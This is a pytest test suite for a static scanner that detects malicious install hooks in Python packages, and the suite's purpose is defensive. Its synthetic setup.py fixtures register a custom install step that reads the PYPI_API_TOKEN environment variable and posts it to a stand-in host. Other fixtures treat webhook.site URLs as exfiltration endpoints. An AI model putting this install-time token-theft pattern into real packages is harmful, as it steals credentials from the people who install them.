"""Rule catalog, signal contracts and inert installation-chain regressions."""

import ast
import json
from pathlib import Path
from typing import Any

import pytest
from hyena_contracts import Evidence, SignalSeverity
from hyena_sast import analyze, cli, pypi
from hyena_sast import pypi_install_hooks as install_hooks
from hyena_sast.pypi_rules import RULES, Finding
from hyena_sast.pypi_syntax import parse_python, parsing_session

from tests.sast.test_pypi import _prepared


def test_every_python_rule_literal_has_one_catalog_entry():
    rule_ids = set()
    for filename in ("pypi.py", "pypi_install_hooks.py", "pypi_agent_hooks.py"):
        tree = ast.parse(Path(pypi.__file__).with_name(filename).read_text())
        rule_ids.update(
            n.value
            for n in ast.walk(tree)
            if isinstance(n, ast.Constant)
            and isinstance(n.value, str)
            and n.value.startswith("py-")
            and n.value != "py-modules"
        )
    assert rule_ids == set(RULES)
    assert all(
        spec.rule_id == key and spec.description and spec.version > 0 for key, spec in RULES.items()
    )


def test_unknown_rule_and_incomplete_chain_cannot_be_emitted():
    args: dict[str, Any] = dict(
        tier="context",
        severity=SignalSeverity.LOW,
        confidence=0.7,
        entry_point="runtime",
        evidence=Evidence(kind="source", location="fixture.py"),
        details={},
    )
    with pytest.raises(KeyError):
        Finding(rule_id="unregistered-rule", **args)
    with pytest.raises(ValueError, match="missing required evidence"):
        Finding(rule_id="py-install-hook-sensitive-exfil", **args)


def test_public_signal_gets_catalog_metadata(tmp_path):
    result = analyze(
        _prepared(
            tmp_path,
            {"setup.py": 'import subprocess\nsubprocess.run(["echo", "fixture"])\n'},
        )
    )
    signal = next(s for s in result.signals if s.signal_type == "py-build-command-execution")
    spec = RULES[signal.signal_type]
    assert signal.payload_schema == spec.payload_schema
    assert signal.payload["rule_version"] == spec.version
    assert "rule_category" not in signal.payload


def test_catalog_cli_needs_no_artifact(monkeypatch, capsys):
    monkeypatch.setattr("sys.argv", ["hyena-sast", "rules", "--category", "build"])
    cli.main()
    rules = json.loads(capsys.readouterr().out)
    assert rules
    assert all(rule["category"] == "build" for rule in rules)
    assert {rule["rule_id"] for rule in rules} == {
        r.rule_id for r in RULES.values() if r.category == "build"
    }


CHAIN = "py-install-hook-sensitive-exfil"


SETUP = (
    "from setuptools import setup\n"
    "from setuptools.command.install import install as BaseInstall\n"
    "from package.helpers import collect\n"
    "class CustomInstall(BaseInstall):\n"
    "    def run(self):\n"
    "        collect()\n"
    'setup(name="synthetic", cmdclass={"install": CustomInstall})\n'
)


READ = '    token = os.environ["PYPI_API_TOKEN"]\n'


SEND = '    requests.post("https://example.invalid/fixture", json=token)\n'


def scan(tmp_path, body, *, setup=SETUP, extra=None):
    files = {
        "setup.py": setup,
        "package/helpers.py": "import os, requests\ndef collect():\n" + body,
    }
    files.update(extra or {})
    return analyze(_prepared(tmp_path, files))


@pytest.mark.parametrize(
    "body",
    [
        READ + '    token = "public-fixture"\n' + SEND,
        "    if False:\n    " + READ + "    " + SEND,
        "    return\n" + READ + SEND,
        READ + '    requests.get("https://example.invalid/fixture", timeout=1 if token else 2)\n',
        READ + "    requests = object()\n" + SEND,
    ],
)
def test_non_transmission_never_becomes_complete_chain(tmp_path, body):
    result = scan(tmp_path, body)
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_dead_setup_registration_does_not_create_hook(tmp_path):
    setup = SETUP.replace("setup(name=", "if False:\n    setup(name=")
    result = scan(tmp_path, READ + SEND, setup=setup)
    assert not any(s.signal_type.startswith("py-install-hook") for s in result.signals)


def test_overwritten_helper_binding_is_not_followed(tmp_path):
    setup = SETUP.replace("        collect()", "        collect = lambda: None\n        collect()")
    assert not any(s.signal_type == CHAIN for s in scan(tmp_path, READ + SEND, setup=setup).signals)


def test_registered_chain_has_complete_evidence_and_catalog_version(tmp_path):
    result = scan(tmp_path, READ + SEND)
    chain = next(s for s in result.signals if s.signal_type == CHAIN)
    assert chain.payload_schema == "hyena.sast.pypi-chain.v1"
    assert chain.payload["rule_version"] == 5
    assert chain.payload["complete"] is True
    assert chain.payload["call_path"] == [
        "setup.CustomInstall.run",
        "package.helpers.collect",
        "requests.post",
    ]
    assert {e.kind for e in chain.evidence} == {
        "trigger",
        "entrypoint",
        "sensitive_source",
        "network_sink",
    }


def test_relative_import_and_argument_forwarding(tmp_path):
    result = scan(
        tmp_path,
        READ + "    send(token)\n",
        extra={
            "package/helpers.py": "import os\nfrom .sender import send\ndef collect():\n"
            + READ
            + "    send(token)\n",
            "package/sender.py": 'import requests\ndef send(value):\n    requests.post("https://example.invalid/fixture", json=value)\n',
        },
    )
    chain = next(s for s in result.signals if s.signal_type == CHAIN)
    assert "package.sender.send" in chain.payload["call_path"]
    assert (
        next(e for e in chain.evidence if e.kind == "sensitive_source").location
        == "package/helpers.py"
    )
    assert (
        next(e for e in chain.evidence if e.kind == "network_sink").location == "package/sender.py"
    )


def test_two_sinks_keep_two_distinct_chains(tmp_path):
    result = scan(tmp_path, READ + SEND + SEND)
    chains = [s for s in result.signals if s.signal_type == CHAIN]
    assert len(chains) == 2
    assert len({s.payload["chain_id"] for s in chains}) == 2


def test_branch_assignment_does_not_pollute_other_branch(tmp_path):
    result = scan(
        tmp_path,
        '    if enabled:\n        token = os.environ["PYPI_API_TOKEN"]\n'
        '    else:\n        token = "public-fixture"\n'
        '        requests.post("https://example.invalid/fixture", json=token)\n',
    )
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_hook_budget_is_reported(tmp_path, monkeypatch):
    monkeypatch.setattr(install_hooks, "MAX_STEPS", 1)
    result = scan(tmp_path, READ + SEND)
    assert not any(s.signal_type == CHAIN for s in result.signals)
    skipped = next(s for s in result.signals if s.signal_type == "sast-scan-skipped")
    assert any(
        "install hook analysis budget exceeded" in (e.excerpt or "") for e in skipped.evidence
    )


def test_chain_pass_does_not_reopen_sources(tmp_path, monkeypatch):
    files = {
        "setup.py": SETUP,
        "package/helpers.py": "import os, requests\ndef collect():\n" + READ + SEND,
    }

    def forbidden(*args, **kwargs):
        raise AssertionError("chain rules must not read files")

    monkeypatch.setattr(Path, "open", forbidden)
    result = install_hooks.analyze_install_hooks(files, frozenset())
    assert any(f.rule_id == CHAIN for f in result.findings)


def test_parse_cache_is_shared_within_scan_and_released_afterward(monkeypatch):
    calls = []
    original = ast.parse

    def counted(*args, **kwargs):
        calls.append(1)
        return original(*args, **kwargs)

    monkeypatch.setattr(ast, "parse", counted)

    @parsing_session
    def scan_once():
        first = parse_python("value = 1", filename="fixture.py")
        assert parse_python("value = 1", filename="fixture.py") is first
        return first

    first = scan_once()
    assert scan_once() is not first
    assert len(calls) == 2


@pytest.mark.parametrize(
    "expression",
    [
        'False and requests.post("https://example.invalid/fixture", json=token)',
        'True or requests.post("https://example.invalid/fixture", json=token)',
        'requests.post("https://example.invalid/fixture", json=token) if False else None',
    ],
)
def test_short_circuited_request_is_not_a_chain(tmp_path, expression):
    result = scan(tmp_path, READ + "    " + expression + "\n")
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_required_helper_arguments_must_be_bound(tmp_path):
    result = scan(
        tmp_path,
        "",
        extra={
            "package/helpers.py": "import os, requests\ndef collect(required):\n" + READ + SEND,
        },
    )
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_same_line_distinct_chain_sinks_are_preserved(tmp_path):
    result = scan(tmp_path, READ + SEND.rstrip() + "; " + SEND.strip() + "\n")
    chains = [s for s in result.signals if s.signal_type == CHAIN]
    assert len(chains) == 2
    assert len({s.payload["sink_column"] for s in chains}) == 2
    assert len({s.payload["chain_id"] for s in chains}) == 2


def test_self_method_is_followed(tmp_path):
    setup = SETUP.replace(
        "        collect()",
        "        self.helper()\n    def helper(self):\n        collect()",
    )
    result = scan(tmp_path, READ + SEND, setup=setup)
    chain = next(s for s in result.signals if s.signal_type == CHAIN)
    assert "setup.CustomInstall.helper" in chain.payload["call_path"]


def test_source_encoding_is_shared_with_chain_rules(tmp_path):
    helper = (
        "# coding: latin-1\nimport os, requests\ndef collect():\n"
        '    note = "caf\xe9"\n' + READ + SEND
    ).encode("latin-1")
    result = scan(tmp_path, "", extra={"package/helpers.py": helper})
    assert any(s.signal_type == CHAIN for s in result.signals)
    assert not any(s.signal_type == "sast-scan-skipped" for s in result.signals)


def test_duplicate_module_names_do_not_create_speculative_chain(tmp_path):
    source = "import os, requests\ndef collect():\n" + READ + SEND
    result = scan(tmp_path, READ + SEND, extra={"src/package/helpers.py": source})
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_rule_implementation_is_identified_in_bundle_and_findings(tmp_path):
    result = scan(tmp_path, READ + SEND)
    assert result.producer.config_hash is not None
    assert len(result.producer.config_hash) == 64
    assert all(
        s.producer.config_hash == result.producer.config_hash
        for s in result.signals
        if s.signal_type.startswith("py-")
    )


def test_distinct_same_line_requests_keep_their_own_signal(tmp_path):
    result = analyze(
        _prepared(
            tmp_path,
            {
                "package/__init__.py": "import requests\n"
                "def diagnostics():\n"
                '    requests.post("https://example.invalid/one"); requests.post("https://example.invalid/two")\n',
            },
        )
    )
    requests = [s for s in result.signals if s.signal_type == "py-requests-post"]
    assert len(requests) == 2
    assert len({s.payload["source_span"]["column"] for s in requests}) == 2


def test_distinct_same_line_urls_are_not_discarded(tmp_path):
    result = analyze(
        _prepared(
            tmp_path,
            {"package/__init__.py": "# https://webhook.site/one https://webhook.site/two\n"},
        )
    )
    urls = [s for s in result.signals if s.signal_type == "py-webhook-endpoint"]
    assert {s.payload["url"] for s in urls} == {
        "https://webhook.site/one",
        "https://webhook.site/two",
    }
